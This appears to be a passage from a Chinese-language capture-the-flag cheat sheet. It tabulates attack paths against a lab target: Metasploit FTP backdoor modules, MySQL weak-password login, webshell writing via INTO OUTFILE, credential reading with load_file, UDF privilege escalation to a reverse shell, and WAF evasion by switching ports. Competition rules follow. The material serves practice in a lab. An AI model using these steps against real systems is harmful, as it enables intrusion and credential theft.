| FTP 版本指纹 → msf exp | `ftp_version` 扫版本 → 对应 `vsftpd_234_backdoor` / `proftpd_modcopy_exec` |
| MySQL 弱口令/空密码 | `mysql -h 靶机IP -u root -p` 登录 → `show databases;` → 找 flag/凭据 |
| MySQL FILE 权限写 Webshell | `select @@secure_file_priv;` → `into outfile '/var/www/html/shell.php'` → 80/443 访问 |
| MySQL 读配置拿凭据 | `select load_file('/var/www/html/config.php');` → 得到数据库/后台账号 → 登录 Web 后台 |
| MySQL UDF 提权 | `mysql_writable_dirs` → `mysql_udf_payload` → 反弹 shell |
| 80 明文 + 443 同站 | 80 上测试被 WAF 拦，换 443 再试；或反之 |
| 证书信息泄露 | `openssl s_client` 看证书 SAN/CN，可能泄露内网域名、邮箱 |
| HTTP 回退 | 443 强制跳 80，或 80 跳 443，注意 Cookie 作用域与 Secure 属性 |
| msf 批量扫描 | `db_nmap -sV -p 21,80,443,3306 靶机IP` → `services` 查看结果 → 按服务选模块 |

---

## 比赛纪律 & 习惯

- 全程 `curl -sS`（静默 + 保留报错）
- URL 带特殊字符用 `-G --data-urlencode`
- Cookie 注意 `PHPSESSID` 和 `security`
- 只用大会电脑 + Ollama 预装模型
- 不连线上 AI、不在聊天室/论坛求助
- 结束立即停手，不提交